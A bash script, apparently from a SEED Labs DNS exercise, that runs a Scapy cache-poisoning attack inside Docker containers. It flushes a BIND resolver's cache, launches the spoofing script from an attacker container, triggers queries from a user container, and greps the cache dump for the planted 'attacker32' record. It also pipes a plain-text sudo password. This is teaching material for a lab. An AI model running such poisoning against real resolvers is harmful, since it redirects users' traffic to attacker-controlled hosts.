#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
c local-dns-server-10.9.0.53 pkill tcpdump
c seed-attacker pkill -f attack
c seed-attacker pkill -f spoof_dns_task
sleep 1

echo "=== 1. 确认接口名并写入脚本"
IFACE=$(ip -br addr | awk '/10\.9\.0\.1\//{print $1; exit}')
echo "IFACE=$IFACE"
sed -i "s/br-[0-9a-f]\{12\}/$IFACE/" /home/seed/lab13/remote/volumes/spoof_dns_task3.py
grep -h IFACE /home/seed/lab13/remote/volumes/spoof_dns_task3.py

echo "=== 2. 暖缓存 + 清缓存"
c user-10.9.0.5 dig www.example.com +short > /dev/null
c local-dns-server-10.9.0.53 rndc flush
c user-10.9.0.5 dig example.com NS +short

echo "=== 3. 起 Scapy 投毒脚本"
printf 'dees\n' | $D docker exec -d seed-attacker python3 /volumes/spoof_dns_task3.py
sleep 2
c seed-attacker pgrep -af spoof_dns_task3

echo "=== 4. 触发"
c user-10.9.0.5 dig www.example.com +short
sleep 1
c user-10.9.0.5 dig abc.example.com +short

echo "=== 5. 缓存证据"
c local-dns-server-10.9.0.53 rndc dumpdb -cache
c local-dns-server-10.9.0.53 grep -n "attacker32" /var/cache/bind/dump.db | head -3

c seed-attacker pkill -f spoof_dns_task3
echo "=== DONE"
